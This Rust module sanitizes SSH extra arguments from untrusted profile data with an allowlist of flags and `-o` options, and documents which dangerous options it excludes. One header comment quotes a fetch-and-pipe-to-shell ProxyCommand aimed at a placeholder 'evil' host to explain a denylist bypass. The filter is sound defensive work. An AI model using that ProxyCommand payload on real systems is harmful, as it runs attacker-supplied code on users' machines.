//! SSH extra-args allowlist filter (SEC-002).
//!
//! Extracted from `profile.rs` to keep that file under the 800-line gate.
//! The policy lives in [`filter_ssh_extra_args`].
//
// SSH extra-args validation (SEC-002)
// =========================================================================
//
// `ssh_extra_args` is a free-form string pushed into the SSH argv. The value
// comes from profile data (imported files, dynamic-profile sources), so it is
// treated as untrusted: it must not be able to add `-o ProxyCommand=...`
// (arbitrary local command execution), forwarding or agent pivots, a config
// override that re-enables those options, or trailing operands (a remote
// command). A denylist cannot express that: OpenSSH accepts both `Key=value`
// and `Key value` for `-o`, so `-o "ProxyCommand curl evil|sh"` arrived as a
// token without `=` and the old key-only check let it through. The filter is
// therefore an allowlist parsed per the ssh_config(5) grammar:
//
// - `-o <option>` / `-o<option>`: the option string may use `Key=value` or
//   `Key value` form; the key must be in `ALLOWED_SSH_OPTIONS`.
// - standalone short flags: every flag character must be in
//   `ALLOWED_SSH_FLAGS`.
// - everything else — bare words (a host or remote-command operand), `--`,
//   unknown flags, `-F`, and option keys off the allowlist — is dropped with
//   a `warn!` log and never reaches the argv.

/// Short flags a profile may pass to `ssh`: connectivity tuning (`-4`, `-6`,
/// `-C`), verbosity (`-q`, `-v`), stdin/session control (`-n`, `-N`, `-T`,
/// `-t`), and backgrounding (`-f`).
///
/// Everything else is dropped. Deliberately absent: `-A` (agent pivot),
/// `-D`/`-R`/`-L` (tunnels), `-W`/`-w` (raw stdio proxy), `-F` (config file
/// override, which could re-enable any dropped option from a file the
/// profile source controls), `-J` (proxy jump), `-M`/`-S`/`-O` (control
/// master), and `-X`/`-Y`/`-x` (X11 forwarding).
const ALLOWED_SSH_FLAGS: &[char] = &['4', '6', 'C', 'q', 'v', 'n', 'N', 'T', 't', 'f'];

/// Option keys a profile may set via `-o`, matched case-insensitively per
/// ssh_config(5). Connectivity tuning and authentication preferences only:
/// nothing here can execute a local command, open a tunnel, forward an agent
/// or X11, or weaken host-key verification.
///
/// Deliberately absent: `ProxyCommand`/`ProxyJump`/`ProxyUseFdpass`
/// (local command execution), `LocalCommand`/`PermitLocalCommand`
/// (local command execution), `KnownHostsCommand` (local command execution),
/// `StrictHostKeyChecking`/`UserKnownHostsFile`/`GlobalKnownHostsFile`
/// (MITM enablement), `ForwardAgent` (credential pivot), the `*Forward`
/// family (tunnels), `IdentityFile`/`IdentityAgent`/`PKCS11Provider`/
/// `SecurityKeyProvider` (credential redirection), `SetEnv`/`SendEnv`
/// (environment leakage), and `RemoteCommand` (a remote command).
const ALLOWED_SSH_OPTIONS: &[&str] = &[
    "AddressFamily",
    "BatchMode",
    "BindAddress",
    "BindInterface",
    "CASignatureAlgorithms",
    "Ciphers",
    "Compression",
    "ConnectTimeout",
    "ExitOnForwardFailure",
    "HostKeyAlgorithms",
    "IdentitiesOnly",
    "KbdInteractiveAuthentication",
    "KexAlgorithms",
    "MACs",
    "NumberOfPasswordPrompts",
    "PasswordAuthentication",
    "PreferredAuthentications",
    "PubkeyAcceptedAlgorithms",
    "PubkeyAuthentication",
    "RequestTTY",
    "ServerAliveCountMax",
    "ServerAliveInterval",
    "TCPKeepAlive",
    "VerifyHostKeyDNS",
];

/// Parse one ssh_config option string (`Key=value` or `Key value`) into
/// `(key, value)`. Returns `None` when no value part is present.
///
/// Per ssh_config(5) an option string is a keyword plus one argument,
/// separated by `=` or whitespace. Leading/trailing whitespace around each
/// side is trimmed.
fn split_ssh_option(s: &str) -> Option<(&str, &str)> {
    let s = s.trim();
    if let Some((key, value)) = s.split_once('=') {
        let value = value.trim();
        if value.is_empty() {
            return None;
        }
        return Some((key.trim(), value));
    }
    let (key, value) = s.split_once(char::is_whitespace)?;
    let value = value.trim();
    if value.is_empty() {
        return None;
    }
    Some((key.trim(), value))
}

/// True when `key` is on the ssh option allowlist (case-insensitive).
fn is_allowed_ssh_option(key: &str) -> bool {
    ALLOWED_SSH_OPTIONS
        .iter()
        .any(|o| o.eq_ignore_ascii_case(key))
}

/// True when `value` is one simple option argument: non-empty printable
/// ASCII with no whitespace, control characters, or quote characters.
///
/// Every allowlisted key takes exactly one such token. A value carrying
/// anything else (an embedded newline with a second keyword, an extra
/// whitespace-separated word, a quote) is either a grammar error for that
/// key or an attempt to smuggle a second directive past the allowlist, and
/// is dropped (SEC-002 review finding).
fn is_simple_ssh_value(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii() && !c.is_control() && !c.is_whitespace() && c != '"' && c != '\'')
}

/// Accept or drop one `-o`-carrying token and its option string, pushing kept
/// tokens onto `filtered`.
///
/// `tok` is the token carrying the `o`/`O` flag character; `opt_str` is the
/// option argument. `arg_is_next_token` is true when the argument arrived as
/// its own token (the exact `-o <option>` form and a cluster ending in
/// `o`/`O`, e.g. `-v4o ConnectTimeout=5`) — the kept pair must then push both
/// tokens, or ssh would consume the next argv entry as the option string.
/// `false` means the joined `-o<option>` form, whose argument lives inside
/// `tok`. Only allowlisted options with one simple value are kept, and the
/// pair is dropped together so the option's argument can never leak into the
/// argv as a bare operand.
fn accept_ssh_option(
    tok: &str,
    opt_str: Option<&str>,
    arg_is_next_token: bool,
    filtered: &mut Vec<String>,
) {
    let Some(opt_str) = opt_str else {
        log::warn!(
            "[SEC-002] dropping {:?} — the option argument is missing",
            tok
        );
        return;
    };
    match split_ssh_option(opt_str) {
        Some((key, value)) if is_allowed_ssh_option(key) && is_simple_ssh_value(value) => {
            filtered.push(tok.to_string());
            if arg_is_next_token {
                filtered.push(opt_str.to_string());
            }
        }
        _ => {
            log::warn!(
                "[SEC-002] dropping SSH option {:?} — key not on the allowlist \
                 or missing its value (passed via {:?})",
                opt_str,
                tok
            );
        }
    }
}

/// Tokenize `ssh_extra_args` with shell-style quoting and keep only
/// allowlisted flags and options (SEC-002).
///
/// Dropped tokens are logged via `warn!` rather than failing the build,
/// because [`Profile::ssh_command_args`] returns `Option`, not `Result`; the
/// security goal (nothing outside the allowlist reaches the argv) is
/// preserved either way. If `shell_words::split` cannot parse the string,
/// every token is dropped.
pub(super) fn filter_ssh_extra_args(extra: &str) -> Vec<String> {
    let tokens = match shell_words::split(extra) {
        Ok(t) => t,
        Err(e) => {
            log::warn!(
                "[SEC-002] dropping all ssh_extra_args: failed to parse as shell tokens: {e}"
            );
            return Vec::new();
        }
    };

    let mut filtered = Vec::with_capacity(tokens.len());
    let mut i = 0;
    while i < tokens.len() {
        let tok = tokens[i].as_str();
        if let Some(body) = tok.strip_prefix('-').filter(|b| !b.is_empty()) {
            // Flag cluster and/or joined `-o<option>`: flag chars run to the
            // first `=`.
            let (flag_chars, joined_value) = body.split_once('=').unwrap_or((body, ""));
            match flag_chars.find(['o', 'O']) {
                // An `o`/`O` inside the cluster: getopt semantics — the rest
                // of the cluster is the option argument (`-voKey=value`), or
                // the next token when the `o` is the last flag char
                // (`-o Key=value`, `-vo Key=value`).
                Some(p) => {
                    if !flag_chars[..p]
                        .chars()
                        .all(|c| ALLOWED_SSH_FLAGS.contains(&c))
                    {
                        log::warn!("[SEC-002] dropping denied SSH flag cluster {:?}", tok);
                        i += 1;
                    } else if flag_chars[p + 1..].is_empty() {
                        // `o` is the last flag char: the option string is the
                        // next token. Both are kept or dropped together.
                        let next = tokens.get(i + 1).map(String::as_str);
                        accept_ssh_option(tok, next, true, &mut filtered);
                        i += if next.is_some() { 2 } else { 1 };
                    } else {
                        // Joined form: the option string is the rest of the
                        // token, self-contained.
                        let rest = &flag_chars[p + 1..];
                        let opt_str: String = if body.contains('=') {
                            format!("{rest}={joined_value}")
                        } else {
                            rest.to_string()
                        };
                        accept_ssh_option(tok, Some(&opt_str), false, &mut filtered);
                        i += 1;
                    }
                }
                // Pure flag cluster: every flag character must be allowlisted.
                None => {
                    if flag_chars.chars().all(|c| ALLOWED_SSH_FLAGS.contains(&c)) {
                        filtered.push(tok.to_string());
                    } else {
                        log::warn!("[SEC-002] dropping denied SSH flag cluster {:?}", tok);
                    }
                    i += 1;
                }
            }
            continue;
        }
        // A bare token — with or without `=` — is a host or remote-command
        // operand in the assembled argv (`ssh ... ConnectTimeout=5 target`
        // would connect to "ConnectTimeout=5"), never an option. Never
        // allowed from profile data (SEC-002).
        if tok.contains('=') {
            log::warn!(
                "[SEC-002] dropping bare SSH option {:?} — a bare token is a \
                 host/command operand; options must be passed via -o",
                tok
            );
        } else {
            // A bare word would be a host or remote-command operand in the
            // assembled argv, and `--` would turn everything after it into
            // operands. Never allowed from profile data.
            log::warn!(
                "[SEC-002] dropping bare token {:?} — not a flag or -o option",
                tok
            );
        }
        i += 1;
    }
    filtered
}
